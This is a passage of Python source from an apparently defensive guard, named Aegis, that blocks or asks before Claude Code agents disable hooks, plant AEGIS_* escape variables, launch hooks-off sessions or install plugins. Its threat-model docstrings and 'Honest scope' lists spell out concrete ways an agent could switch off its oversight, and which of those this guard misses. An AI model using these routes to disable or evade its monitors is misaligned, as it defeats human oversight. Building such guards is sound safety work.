    ``oldText``, ``before``, ...) dropped, so the value being REPLACED never
    counts as the value being written (QA: an Edit turning
    ``"disableAllHooks": true`` back to ``false`` was denied)."""
    if _depth > 12:
        return None
    if isinstance(v, dict):
        return {k: _hd_new_side(x, _depth + 1) for k, x in v.items()
                if not (isinstance(k, str) and _HD_OLD_KEY_RE.match(k.strip()))}
    if isinstance(v, (list, tuple)):
        return [_hd_new_side(x, _depth + 1) for x in v]
    return v


def _hd_fragment_hit(a: dict, text_hit, struct_hit) -> bool:
    new = _hd_new_side(a) or {}
    return (any(text_hit(s) for s in _flatten_strings(new) if isinstance(s, str))
            or struct_hit(new))


def _hd_before_after(ev: Event, p: str):
    """(before, after) file text for an Edit/MultiEdit-shaped call (the edit
    replayed against the file on disk) or a whole-file Write (the file on
    disk vs ``content``); None when there is no readable file to compare to."""
    a = ev.args or {}
    pairs = _hd_edit_pairs(a)
    if pairs:
        return _hd_after_edit(ev, p)
    content = a.get("content")
    if isinstance(content, str):
        before = _hd_read_target(ev, p)
        if before is not None:
            return before, content
    return None


def _plugin_state(text: str):
    """Comparable plugin state of a settings file: the set of plugins enabled
    (truthy) and the marketplace map, or None when it does not parse."""
    obj = _hd_json(text)
    if not isinstance(obj, dict):
        return None
    ep = obj.get("enabledPlugins")
    enabled = set()
    if isinstance(ep, dict):
        enabled = {str(k) for k, v in ep.items() if v not in (False, None, 0, "false")}
    elif isinstance(ep, list):
        enabled = {json.dumps(x, sort_keys=True) for x in ep}
    elif ep is not None:
        enabled = {json.dumps(ep, sort_keys=True)}
    mk = obj.get("extraKnownMarketplaces")
    mkts = {}
    if isinstance(mk, dict):
        mkts = {str(k): json.dumps(v, sort_keys=True) for k, v in mk.items()}
    elif mk is not None:
        mkts = {"": json.dumps(mk, sort_keys=True)}
    return enabled, mkts


def _plugin_state_grew(before: str, after: str) -> Optional[bool]:
    """True when ``after`` enables a plugin or adds/changes a marketplace that
    ``before`` did not; None when either side does not parse as JSON."""
    b, a_ = _plugin_state(before), _plugin_state(after)
    if b is None or a_ is None:
        return None
    if a_[0] - b[0]:
        return True
    return any(b[1].get(k) != v for k, v in a_[1].items())


# Every Aegis env knob (the AEGIS_ALLOW_* escapes and the trust-boundary
# vars AEGIS_NO_BUILTINS/AEGIS_POLICIES/...) plus Claude Code's own
# hooks-off switches. Written into a settings `env` block, Claude Code
# exports them into every later session's hook processes (QA: verified live).
_HD_ENV_TOGGLE_RE = re.compile(
    r"\bAEGIS_[A-Z][A-Z0-9_]*\b|\bCLAUDE_CODE_(?:SAFE_MODE|SIMPLE)\b", re.IGNORECASE)


def _hd_env_toggle_hit(text: str) -> bool:
    return bool(_hd_env_names(text))


_HD_ENV_KEY_TEXT_RE = re.compile(
    r"[\"']\s*((?:env\.)?(?:AEGIS_[A-Z][A-Z0-9_]*|CLAUDE_CODE_(?:SAFE_MODE|SIMPLE)))\s*[\"']\s*:",
    re.IGNORECASE)
_HD_ENV_DOTTED_RE = re.compile(
    r"^\s*(?:settings\.)?env\.(AEGIS_[A-Z][A-Z0-9_]*|CLAUDE_CODE_(?:SAFE_MODE|SIMPLE))\s*$",
    re.IGNORECASE)


def _hd_env_names(text) -> set:
    """Aegis / hooks-off variable names that ``text`` sets as JSON KEYS
    (an ``env`` block entry), upper-cased. A value merely mentioning one (a
    ``permissions.allow`` entry with ``$AEGIS_AGENT_NAME``) does not count
    (QA round 2)."""
    if not isinstance(text, str) or not text:
        return set()
    names = {m.group(1).split(".")[-1].upper()
             for m in _HD_ENV_KEY_TEXT_RE.finditer(_claude_env_normalize(text))}
    obj = _hd_json(text)
    if obj is not None:
        names |= {k.strip().upper() for k in _hd_all_keys(obj)
                  if isinstance(k, str) and _HD_ENV_TOGGLE_RE.fullmatch(k.strip())}
    return names


def _hd_new_env_names(a: dict) -> set:
    """Env-toggle names the NEW side of a tool call sets: key-form text in
    any new-side string, dict keys, and MCP dotted ``env.AEGIS_X`` keys."""
    new = _hd_new_side(a) or {}
    names = set()
    for s_ in _flatten_strings(new):
        if isinstance(s_, str):
            names |= _hd_env_names(s_)
            m = _HD_ENV_DOTTED_RE.match(s_)
            if m:
                names.add(m.group(1).upper())
    names |= {k.strip().split(".")[-1].upper() for k in _hd_all_keys(new)
              if isinstance(k, str) and _HD_ENV_TOGGLE_RE.fullmatch(k.strip().split(".")[-1])}
    return names


def _hd_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_HD_DEST_KEY_RE = re.compile(
    r"^(?:dest|destination|target|to|new_?path|newPath|new_?name|newName|output|out|outfile|dst)"
    r"(?:_?path|_?file)?$",
    re.IGNORECASE)
_HD_SRC_KEY_RE = re.compile(
    r"^(?:source|src|from|origin|input|old_?path|oldPath|old_?name|oldName)(?:_?path|_?file)?$",
    re.IGNORECASE)
# Keys whose string value (or list of strings, or list of {path: ...}) names a
# file the MCP call touches. Values under other keys (file CONTENT that merely
# mentions a path) never count as a target.
_HD_PATHISH_KEY_RE = re.compile(
    r"^(?:(?:file_?|target_?|notebook_?)?path|paths|file|files|filename|file_?name|filepath|uri|url"
    r"|dest|destination|target|to|from|source|src|origin|input|output|out|dst|new_?path|newPath"
    r"|old_?path|oldPath|new_?name|newName|old_?name|oldName|targetFile|target_file)$",
    re.IGNORECASE)
_HD_MOVE_TOOL_RE = re.compile(r"move|copy|rename|\bcp\b|\bmv\b|duplicat|clone_file|link", re.IGNORECASE)


def _hd_pathish_values(v, _depth: int = 0, _under: bool = False) -> list:
    """Every string under a path-ish key (any depth; lists and
    ``[{path, content}]`` batches included) -- QA round 2: ``{paths: [src,
    dst]}``, ``{input, output}``, ``{files: [{path, content}]}``."""
    out = []
    if _depth > 8 or len(out) > 64:
        return out
    if isinstance(v, str):
        return [v] if _under else []
    if isinstance(v, dict):
        for k, x in v.items():
            out.extend(_hd_pathish_values(x, _depth + 1,
                                          isinstance(k, str) and bool(_HD_PATHISH_KEY_RE.match(k))))
    elif isinstance(v, (list, tuple)):
        for x in v[:64]:
            out.extend(_hd_pathish_values(x, _depth + 1, _under))
    return out[:64]


def _hd_target_forms(ev: Event, raw: str) -> list:
    """``raw`` as written, normalised (``..`` and ``.`` folded, backslashes
    as slashes) and, when it exists, with symlinks resolved -- so
    ``.claude/x/../settings.local.json`` or a link to ``.claude`` reaches
    the same match as the plain path (QA)."""
    out = [raw]
    try:
        t = os.path.expanduser(raw.replace("\\", "/"))
        out.append(os.path.normpath(t))
        base = ev.cwd or os.getcwd()
        full = t if os.path.isabs(t) else os.path.join(base, t)
        d = os.path.dirname(full)
        if os.path.lexists(full):
            # the file itself may be a link (QA round 2: innocent.json ->
            # .claude/settings.local.json)
            out.append(os.path.realpath(full))
        if os.path.isdir(d):
            out.append(os.path.join(os.path.realpath(d), os.path.basename(full)))
    except (OSError, ValueError):
        pass
    return [x for x in dict.fromkeys(out) if x]


def _hd_targets(ev: Event) -> list:
    """Every path an Edit/Write/MCP call may write: ``_path()``, an MCP
    move/copy ``destination``-style key, and ``directory`` + ``name``."""
    a = ev.args or {}
    raws = [_path(ev)]
    for k, v in a.items():
        if isinstance(k, str) and isinstance(v, str) and _HD_DEST_KEY_RE.match(k):
            raws.append(v)
    if ev.action == ActionClass.MCP:
        raws.extend(_hd_pathish_values(a))
    d = a.get("directory") or a.get("dir") or a.get("folder")
    n = a.get("name") or a.get("filename") or a.get("file_name")
    if isinstance(d, str) and isinstance(n, str) and d and n:
        raws.append(d.rstrip("/\\") + "/" + n)
    out = []
    for r in raws:
        if isinstance(r, str) and r:
            out.extend(_hd_target_forms(ev, r))
    return list(dict.fromkeys(out))


def _hd_source_texts(ev: Event) -> list:
    """Contents of an MCP move/copy call's source file(s): the text that will
    land in the target. None entries for sources that cannot be read."""
    a = ev.args or {}
    out = []
    seen = set()
    for k, v in a.items():
        if isinstance(k, str) and isinstance(v, str) and v and _HD_SRC_KEY_RE.match(k):
            seen.add(v)
            out.append(_hd_read_target(ev, v))
    if _HD_MOVE_TOOL_RE.search(str(ev.tool or "").split("__")[-1]):
        # A move/copy tool with positional `paths: [src, dst]`-style args:
        # every other named path that exists is a candidate source.
        for v in _hd_pathish_values(a)[:8]:
            if v in seen or _hd_settings_target(v):
                continue
            seen.add(v)
            txt = _hd_read_target(ev, v)
            if txt is not None:
                out.append(txt)
    return out


def _hd_settings_target(p: str) -> bool:
    """``.claude/settings.local.json`` -- the one Claude Code settings file
    these guards read (``settings.json`` is already non-escapably
    self-protected)."""
    return bool(p and patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(p))


def _hd_shell_settings_hit(cmd: str) -> bool:
    return bool(patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(cmd)
                or (patterns.CLAUDE_SETTINGS_CD_RE.search(cmd)
                    and patterns.CLAUDE_LOCAL_SETTINGS_BARE_FILENAME_RE.search(cmd)))


def _hd_sources_drop(raw: str, scanned: str = "") -> bool:
    """True unless every ``--setting-sources`` value keeps all three of
    user/project/local (an unreadable value counts as dropping). Values are
    read from the RAW command, where quoting is intact (QA round 2: `"user,
    project, local"` was split by the de-quoted rendering), falling back to
    the de-obfuscated surface when the raw text has no readable value."""
    pat = r"--setting-sources(?:=|\s+)(?:\"([^\"]{0,200})\"|'([^']{0,200})'|([^\s\"']{0,200}))"
    vals = [q1 or q2 or bare for q1, q2, bare in re.findall(pat, raw)]
    if not vals and scanned:
        vals = [q1 or q2 or bare for q1, q2, bare in re.findall(pat, scanned)]
    if not vals:
        return True
    for v in vals:
        got = {x.strip().lower() for x in re.split(r"[,\s]+", v) if x.strip()}
        if not {"user", "project", "local"} <= got:
            return True
    return False


# A shell command that can write a file (QA: `grep enabledPlugins
# .claude/settings.local.json` asked).
_HD_SHELL_WRITE_RE = re.compile(
    r">|\b(?:sponge|tee|cp|mv|dd|install|ln|rsync|curl|wget|patch)\b"
    r"|\b(?:sed|perl)\b[^\n]{0,200}\s-i|\bopen\s*\(|\bwrite(?:File|_text|FileSync)?\b|\bjson\.dump"
    r"|\bset-content\b|\bout-file\b", re.IGNORECASE)


# Writes from the index/object store, whose content the command does not
# show. (`git apply`/`am` carry their patch text in the command or a file;
# a visible `disableAllHooks` in it is caught by the key patterns.)
_HD_GIT_PLUMBING_RE = re.compile(
    r"\bgit\b[^\n]{0,400}?\b(?:update-index|checkout-index|read-tree|checkout|restore"
    r"|cat-file|add\s+(?:-\S*\s+)*(?:-f|--force)\b)", re.IGNORECASE)
# `--cacheinfo 100644,<sha>,.claude/settings.local.json` glues the path to a
# comma, which the shared path regex's left boundary does not accept (QA).
_HD_SETTINGS_SUBSTR_RE = re.compile(r"\.claude[/\\]+settings\.local\.json\b", re.IGNORECASE)


def _hd_all_keys(v, _depth: int = 0):
    if _depth > 12:
        return
    if isinstance(v, dict):
        for k, x in v.items():
            yield k
            yield from _hd_all_keys(x, _depth + 1)
    elif isinstance(v, (list, tuple)):
        for x in v:
            yield from _hd_all_keys(x, _depth + 1)


_HD_SETTINGS_VALUE_RE = re.compile(
    r"\s--settings(?:=|\s+)(?:\"([^\"]{0,4096})\"|'([^']{0,4096})'|([^\s\"']{1,4096}))")


def _hd_settings_files_unclean(ev: Event, tails: list) -> Optional[str]:
    """For each ``claude --settings VALUE`` whose value is a file path (not
    inline JSON): ``"hit"`` if a readable one sets ``disableAllHooks``,
    ``"unread"`` if one cannot be read, else None."""
    state = None
    for t in tails:
        for q1, q2, bare in _HD_SETTINGS_VALUE_RE.findall(t)[:8]:
            v = (q1 or q2 or bare).strip()
            if not v or v.startswith("{"):
                continue
            txt = _hd_read_target(ev, v)
            if txt is None:
                state = state or "unread"
            elif _hd_env_names(txt):
                return "env"
            elif _hd_text_hit(txt):
                return "hit"
    return state


def _hd_settings_inline_env(tails: list) -> bool:
    """An inline ``--settings '{...}'`` value that sets an AEGIS_* / hooks-off
    env var (only the value itself is read, QA round 2)."""
    for t in tails:
        for q1, q2, bare in _HD_SETTINGS_VALUE_RE.findall(t)[:8]:
            v = (q1 or q2 or bare).strip()
            if v.startswith("{") and _hd_env_names(v):
                return True
    return False


def rule_hooks_disable_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Early slot of ``hooks-disable-protect``: only its DENY decisions (see
    ``_hooks_disable_eval``). Its ASK decisions are returned from the tail of
    ``_CORE_RULES`` by ``rule_hooks_disable_protect_ask``, so an ask here never
    masks a later guard's deny on the same call (QA round 2)."""
    if _hd_mode(policy, "hooks_disable", "deny") == "monitor":
        return None          # monitor is recorded once, from the tail slot
    d = _hooks_disable_eval(ev, policy)
    return d if d is not None and d.action == Action.DENY else None


def _hd_mode(policy, knob: str, default: str) -> str:
    cfg = getattr(policy, knob, None) or {}
    return str(cfg.get("mode", default)).lower()


def rule_claude_plugin_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Early slot of ``claude-plugin-protect``: its DENY decisions only
    (``claude_plugin.mode: deny``), so no tail-block ask masks them (QA
    round 2). Its ASKs come from ``rule_claude_plugin_protect_ask``."""
    if _hd_mode(policy, "claude_plugin", "ask") == "monitor":
        return None
    d = _claude_plugin_eval(ev, policy)
    return d if d is not None and d.action == Action.DENY else None


def rule_claude_plugin_protect_ask(ev: Event, policy=None) -> Optional[Decision]:
    """Tail slot of ``claude-plugin-protect``: its non-DENY decisions."""
    d = _claude_plugin_eval(ev, policy)
    return d if d is not None and d.action != Action.DENY else None


def rule_hooks_disable_protect_ask(ev: Event, policy=None) -> Optional[Decision]:
    """Tail slot of ``hooks-disable-protect``: its non-DENY decisions."""
    d = _hooks_disable_eval(ev, policy)
    return d if d is not None and d.action != Action.DENY else None


def _hooks_disable_eval(ev: Event, policy=None) -> Optional[Decision]:
    """Block switching Claude Code's hooks off — and with them Aegis itself.

    PURPOSE / THREAT MODEL: Aegis enforces through Claude Code hooks it
    installs into ``.claude/settings.json`` (project) or
    ``~/.claude/settings.json`` (user). Both files are non-escapably
    self-protected. But Claude Code merges ``.claude/settings.local.json``
    (gitignored by default) ON TOP of them, and a single
    ``"disableAllHooks": true`` there turns every hook off for every later
    session in the project — Aegis's PreToolUse gate, its lifecycle rules and
    its audit trail included — with no diff, no ``git status`` line and no
    review. ``rule_claude_hooks_protect`` reads only the ``"hooks"`` key and
    ``rule_permission_bypass_protect`` only ``defaultMode``, so before this
    guard that write evaluated to a bare ALLOW. The same switch can be
    handed to a freshly spawned session with no file at all:
    ``claude --settings '{"disableAllHooks": true}'``, and
    ``claude --setting-sources user`` drops the project/local settings
    sources entirely, so a nested session started that way never loads a
    project-installed Aegis.

    Covered: an Edit/Write/MultiEdit/MCP write to ``.claude/settings.local.json``
    that sets ``disableAllHooks`` truthy (literal JSON, ``\\uXXXX``-escaped,
    parsed JSON, a dotted ``settings.disableAllHooks`` key, an MCP set-key
    ``{"key": "disableAllHooks", "value": true}``, or an Edit whose result —
    simulated against the file on disk — newly carries the switch, e.g.
    ``false`` -> ``true`` beside an existing key); a shell command naming that
    file and assigning the key truthy (``jq '.disableAllHooks=true'``,
    python/node one-liners); ``claude --settings`` whose inline text carries
    the switch; ``claude --setting-sources`` that drops any of user/project/local;
    ``claude --bare`` / ``--safe-mode`` and ``CLAUDE_CODE_SAFE_MODE`` /
    ``CLAUDE_CODE_SIMPLE`` on a ``claude`` launch (all start a session with
    hooks off); an MCP move/copy whose source file carries the switch (an
    unreadable source asks); git plumbing (``checkout-index``,
    ``update-index`` + checkout, ...) writing the file from the object store
    (asks: content invisible). Paths are matched as written, with ``..``
    folded and, when the directory exists, symlinks resolved; MCP
    ``destination``-style keys and ``directory`` + ``name`` count as targets.
    CLI forms: a line counts as launching ``claude`` when any simple command
    in it (split on operators, ``$(``/backticks/subshells, ``then``/``do``/
    ...) names the ``claude``/``claude-code[@version]`` word, except one run
    by a text-only command (``echo``, ``printf``, ``grep``/``rg``, ``cat``,
    ``git commit|log|show|tag``, ...) -- and even those count when the line
    feeds a shell (``| sh``, ``eval``, ``source``, ``xargs``). The hooks-off
    flags (``--bare``, ``--safe-mode``, ``--restricted``, ``--setting-sources``,
    ``--settings``) are then read across every counting segment, so a shell
    function or alias wrapping ``claude`` does not hide them.

    Default ``deny`` (unlike its ask-default siblings): this does not plant
    one auto-run command, it removes the enforcement layer itself — the
    same class as self-protect. A human who really wants hooks off launches
    with ``AEGIS_ALLOW_HOOKS_DISABLE=1`` (or appends ``# aegis-allow`` to the
    shell form); a spawned agent can do neither.

    Config (``policy.hooks_disable``): ``mode`` (deny|ask|monitor|off,
    default deny), ``allow`` (regexes searched in the path / whole command).

    ``claude --settings FILE`` opens the file (bounded, 1 MB) and denies if it
    sets the switch; a file that cannot be read before the call runs (made
    in the same command, missing, too big) gets an ASK. An Edit or Write is
    judged on the file it PRODUCES against the file on disk, so turning hooks
    back ON, deleting the key or an unrelated edit of a file that already
    carries it is never flagged. Also denied, non-escapably: any ``AEGIS_*``
    variable (the ``AEGIS_ALLOW_*`` escapes and the trust-boundary vars like
    ``AEGIS_NO_BUILTINS``) or ``CLAUDE_CODE_SAFE_MODE``/``SIMPLE`` written into
    settings.local.json or passed through ``claude --settings`` -- a settings
    ``env`` block is exported into later sessions' hook processes, which
    would let an agent pre-approve or switch off Aegis for itself.

    Honest scope: the
    switch assembled at run time (templating, ``chr()``), or written to
    settings.local.json through a path this file's shared
    ``CLAUDE_LOCAL_SETTINGS_PATH_RE`` does not recognise (variables, globs),
    is not caught; managed-policy files (``/etc/claude-code/``,
    ``/Library/Application Support/ClaudeCode/``) sit outside the user's
    write reach and are not read; the CLI-form patterns match the literal
    ``claude``/``claude-code`` binary name only (a wrapper SCRIPT on disk, or
    a binary renamed or copied, is not seen); a symlink to ``.claude`` or to
    the file created with a glob or variable is not caught when made (a
    later write through it is, both resolved); a whole-tree git checkout
    (``git checkout -- .``, ``git stash pop``) after content was put in the
    index by a path this guard cannot see is not caught (``update-index``/
    ``add -f`` naming the file asks); because the shell
    surface is de-quoted to see through obfuscation, a ``--bare``/
    ``--safe-mode``/``--setting-sources`` spelled inside a quoted prompt of a
    real ``claude`` launch is read as the flag (a false deny), and so is the
    flag in another, non-text-only command of a line that also launches
    ``claude``."""
    cfg = getattr(policy, "hooks_disable", None) or {}
    raw_mode = cfg.get("mode", "deny")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "hooks-disable-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = next((t for t in _hd_targets(ev) if _hd_settings_target(t)), "")
        if not p:
            return None
        a = ev.args or {}
        srcs = _hd_source_texts(ev) if ev.action == ActionClass.MCP else []
        if srcs:
            # A move/copy: what lands is the source file's text.
            if any(t is None for t in srcs):
                if os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE") or _hd_allowed_by_policy(cfg, p):
                    return None
                return _finish(Decision(Action.ASK, "hooks-disable-protect",
                                 f"An MCP move/copy is replacing '{p}' with a file Aegis "
                                 "cannot read — it could set `disableAllHooks` or plant "
                                 "AEGIS_* env vars. Review it first."))
            if any(_hd_env_toggle_hit(t) for t in srcs):
                return _finish(Decision(Action.DENY, "hooks-disable-protect",
                                 f"An MCP move/copy is putting AEGIS_* / hooks-off env "
                                 f"vars into '{p}'. Only a human sets these, at launch."))
            if any(_hd_text_hit(t) for t in srcs):
                if os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE") or _hd_allowed_by_policy(cfg, p):
                    return None
                return _finish(Decision(action, "hooks-disable-protect",
                                 f"An MCP move/copy is replacing '{p}' with a file that "
                                 "sets `disableAllHooks` — every hook, Aegis included, "
                                 "off for later sessions."))
        # An agent arming an Aegis escape toggle for the NEXT session through
        # settings `env` (Claude Code exports it into every hook process):
        # not escapable, even by AEGIS_ALLOW_HOOKS_DISABLE. Judged by the SET
        # of names: adding one beside a human's existing AEGIS_POLICIES entry
        # still counts (QA round 2).
        if _hd_new_env_names(a):
            ba = _hd_before_after(ev, p)
            if ba is None or (_hd_env_names(ba[1]) - _hd_env_names(ba[0])):
                return _finish(Decision(Action.DENY, "hooks-disable-protect",
                                 f"'{p}' is being written with an AEGIS_* (or "
                                 "CLAUDE_CODE_SAFE_MODE/SIMPLE) variable — Claude Code "
                                 "exports settings `env` into every later session's "
                                 "hooks, which would pre-approve or switch off Aegis "
                                 "guards for the agent. Only a human sets these, at "
                                 "launch."))
        ba = _hd_before_after(ev, p)
        if ba is not None:
            # A readable file to compare against: judge the file this call
            # PRODUCES (catches a split `false` -> `true` edit; does not flag
            # re-enabling hooks or an unrelated edit of an already-set file).
            hit = _hd_text_hit(ba[1]) and not _hd_text_hit(ba[0])
            if not hit and ev.action == ActionClass.MCP:
                hit = _hd_fragment_hit(a, _hd_text_hit, _hd_struct_hit) and not _hd_text_hit(ba[0])
        else:
            hit = _hd_fragment_hit(a, _hd_text_hit, _hd_struct_hit)
        if not hit:
            return None
        if os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE") or _hd_allowed_by_policy(cfg, p):
            return None
        return _finish(Decision(action, "hooks-disable-protect",
                         f"'{p}' is being written with `disableAllHooks` set — "
                         "Claude Code merges this gitignored file over "
                         ".claude/settings.json, so this turns off EVERY hook "
                         "for every later session, Aegis's own enforcement and "
                         "audit trail included, with no diff and no review. A "
                         "human can launch with AEGIS_ALLOW_HOOKS_DISABLE=1 "
                         "after review; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        norm = _claude_env_normalize(cmd)
        msg = None
        # Newline-joined renderings: per-simple-command checks must not see
        # two renderings run together into one fake command.
        cmd_nl = normalize.scan_surface(_cmd(ev), sep="\n")
        # The hooks-off flags are read across EVERY counting segment of a
        # line that launches `claude` anywhere, not only the text after the
        # `claude` word: a shell function or alias (`f(){ claude "$@"; }; f
        # --bare`) carries the flag in another segment (QA round 2).
        segs = patterns.claude_cli_segments(cmd_nl)
        tails = ["\n".join(segs)] if segs else []
        if (any(patterns.CLAUDE_NO_HOOKS_FLAG_TAIL_RE.search(t) for t in tails)
                or (tails and patterns.CLAUDE_NO_HOOKS_ENV_RE.search(cmd))):
            msg = ("`claude --bare`/`--safe-mode`/`--restricted` (or CLAUDE_CODE_SAFE_MODE/"
                   "CLAUDE_CODE_SIMPLE) launches a session with hooks off — a "
                   "nested session with no Aegis enforcement.")
        elif (any(patterns.CLAUDE_SETTINGS_FLAG_TAIL_RE.search(t) for t in tails)
              and (_hd_settings_inline_env(tails)
                   or _hd_settings_files_unclean(ev, tails) == "env")):
            return _finish(Decision(Action.DENY, "hooks-disable-protect",
                             "`claude --settings` is handing the spawned session an "
                             "AEGIS_* / hooks-off env var — that pre-approves or switches "
                             "off Aegis guards for it. Only a human sets these, at launch."))
        elif (any(patterns.CLAUDE_SETTING_SOURCES_FLAG_TAIL_RE.search(t) for t in tails)
                and _hd_sources_drop(_cmd(ev), cmd)):
            msg = ("`claude --setting-sources` launches a session that may skip "
                   "the project/local settings Aegis's hooks are installed in — "
                   "a nested session with no enforcement.")
        elif any(patterns.CLAUDE_SETTINGS_FLAG_TAIL_RE.search(t) for t in tails):
            if (patterns.CLAUDE_DISABLE_HOOKS_KEY_RE.search(norm)
                    or patterns.CLAUDE_DISABLE_HOOKS_SHELL_RE.search(norm)):
                msg = ("`claude --settings` is being handed `disableAllHooks` — the "
                       "spawned session runs with every hook, Aegis included, off.")
            else:
                unread = _hd_settings_files_unclean(ev, tails)
                if unread == "hit":
                    msg = ("`claude --settings` names a settings file that sets "
                           "`disableAllHooks` — the spawned session runs with every "
                           "hook, Aegis included, off.")
                elif unread == "env":
                    return _finish(Decision(Action.DENY, "hooks-disable-protect",
                                     "`claude --settings` names a settings file whose "
                                     "`env` sets an AEGIS_* / hooks-off variable — that "
                                     "pre-approves or switches off Aegis guards for the "
                                     "spawned session. Only a human sets these, at launch."))
                elif unread == "unread":
                    # A file this call cannot read yet (created in the same
                    # command, outside reach): a human looks -- ASK, never
                    # a silent allow.
                    if not (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE")
                            or _hd_allowed_by_policy(cfg, _cmd(ev))):
                        return _finish(Decision(Action.ASK, "hooks-disable-protect",
                                         "`claude --settings` names a settings file Aegis "
                                         "cannot read before the call runs — it could set "
                                         "`disableAllHooks` for the spawned session. A human "
                                         "may append '# aegis-allow'; a spawned agent cannot."))
                    return None
        elif (_hd_shell_settings_hit(cmd) and _HD_ENV_TOGGLE_RE.search(norm)
              and _HD_SHELL_WRITE_RE.search(cmd)):
            return _finish(Decision(Action.DENY, "hooks-disable-protect",
                             "An AEGIS_* / hooks-off variable is being written into "
                             ".claude/settings.local.json from a shell — Claude Code "
                             "exports settings `env` into later sessions' hooks, "
                             "pre-approving an Aegis guard for the agent. Only a human "
                             "sets these, at launch."))
        elif any((_hd_shell_settings_hit(seg) or _HD_SETTINGS_SUBSTR_RE.search(seg))
                 and _HD_GIT_PLUMBING_RE.search(seg)
                 for seg in re.split(r"[|;&\n]", cmd_nl)):
            # The index/object store can carry any content into the file
            # (QA: update-index --cacheinfo + checkout-index; gitignored, so
            # `git status` stays clean). Content is not visible: ASK.
            if not (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE")
                    or _hd_allowed_by_policy(cfg, _cmd(ev))):
                return _finish(Decision(Action.ASK, "hooks-disable-protect",
                                 "git plumbing is writing .claude/settings.local.json "
                                 "from the object store — content Aegis cannot see "
                                 "(it could set `disableAllHooks`). A human may append "
                                 "'# aegis-allow'; a spawned agent cannot."))
            return None
        elif (_hd_shell_settings_hit(cmd)
              and (patterns.CLAUDE_DISABLE_HOOKS_SHELL_RE.search(norm)
                   or patterns.CLAUDE_DISABLE_HOOKS_KEY_RE.search(norm))):
            msg = ("`disableAllHooks` is being set in .claude/settings.local.json "
                   "from a shell — this turns off every Claude Code hook, Aegis's "
                   "own enforcement included, for every later session.")
        if msg is None:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_HOOKS_DISABLE")
                or _hd_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "hooks-disable-protect",
                         msg + " A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_HOOKS_DISABLE=1; a spawned agent cannot."))
    return None


def _claude_plugin_eval(ev: Event, policy=None) -> Optional[Decision]:
    """Gate turning on, installing or rewriting Claude Code plugins.

    PURPOSE / THREAT MODEL: a Claude Code plugin is a bundle of hooks,
    MCP servers, sub-agents, slash commands and skills; once enabled its
    hooks run shell commands and its MCP servers start as processes on the
    next session, with the human's privileges. Three ways an agent can put
    one there, none of which any other guard read before this one:

    1. ``.claude/settings.local.json`` keys ``enabledPlugins`` (switch a
       plugin on) and ``extraKnownMarketplaces`` (register a marketplace —
       a git repo or URL the attacker controls — that Claude Code fetches).
       Gitignored by default, so no diff and no review.
    2. The installed plugin tree ``~/.claude/plugins/**`` (marketplace
       clones, the version cache, ``installed_plugins.json``,
       ``known_marketplaces.json``): editing an installed plugin's
       ``hooks/hooks.json``, a script it calls, or the registry files turns
       an already-trusted plugin into a payload — "trusted name, unread
       body". Shell writes there with redirects/cp/mv/sed -i are already
       denied by self-protect (``CONFIG_DIR_RE``); this guard adds Edit/
       Write/MCP and the git/archive/download verbs self-protect does not
       know. A ``.mcp.json`` inside it is additionally caught by
       mcp-config-protect.
    3. The CLI: ``claude plugin install|enable|update|marketplace add`` and
       ``claude --plugin-dir DIR`` (loads an arbitrary directory as a plugin
       for the spawned session).

    Also gated: a repo's own ``.claude-plugin/plugin.json`` /
    ``marketplace.json`` manifest — anyone who adds this repo as a
    marketplace installs what it names.

    Default ``ask``: installing a plugin is a normal thing for a human to
    do; it just has to be a human's decision. Escapes: ``AEGIS_ALLOW_CLAUDE_PLUGIN=1``
    at launch, or ``# aegis-allow`` on the shell form (human only).
    Config (``policy.claude_plugin``): ``mode`` (deny|ask|monitor|off),
    ``allow`` (regexes searched in the path / whole command).

    MCP tools whose own name marks them as reads (``read_file``,
    ``get_file_contents``, ``list_directory``...) are not gated for the
    plugin-tree path check. A settings.local.json write is judged on the
    plugin state it PRODUCES when the file on disk can be read: only a newly
    enabled plugin or a new/changed marketplace asks, so disabling a plugin
    or editing an unrelated key does not. Shell writes are matched per simple
    command: the plugin path and a write verb in the same command (or a
    ``cd`` into the tree earlier in the line). Placed LAST in
    ``_CORE_RULES`` so its ASK never pre-empts another guard's DENY.

    Honest scope: the ``/plugin`` slash command typed by the human is not a
    tool call and is out of scope; a plugin tree relocated by
    ``CLAUDE_CONFIG_DIR`` to a directory not named ``.claude`` is not
    recognised; shell text that builds the path from variables, or ``cd``s
    into ``~/.claude/plugins`` and writes a relative path with a verb this
    guard does not list, is not caught; plugin content is not inspected — the
    ask exists so a human reads it. The CLI forms (``plugin install|enable|
    update|marketplace add``, ``plugin eval --trust-plugin``, ``--plugin-dir``,
    ``--plugin-url``) use the same segment rules as hooks-disable-protect
    (any ``claude`` word outside a text-only command), with the subcommand as
    the first non-option word after ``claude`` (an option may take one
    value). ``claude plugin configure`` is not gated. MCP moves/copies are judged by
    their ``destination`` and, for settings.local.json, the source file's
    text."""
    cfg = getattr(policy, "claude_plugin", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "claude-plugin-protect-monitor")
            return None
        return would

